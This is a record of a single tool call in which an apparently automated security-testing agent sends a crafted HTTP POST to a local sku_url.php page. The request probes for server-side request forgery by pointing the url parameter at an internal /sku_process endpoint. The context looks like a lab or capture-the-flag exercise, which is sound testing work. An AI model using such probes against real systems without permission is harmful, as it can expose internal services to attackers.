# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_url.php forwards POST body to internal /sku_process by sending raw HTTP request with full Content-Length and form body containing sku parameter","directly_call_identifier":"ssrf_probe_sku_process_post_forward","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 62\n\nurl=http://127.0.0.1:4455/sku_process\u0026sku=TRF123\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

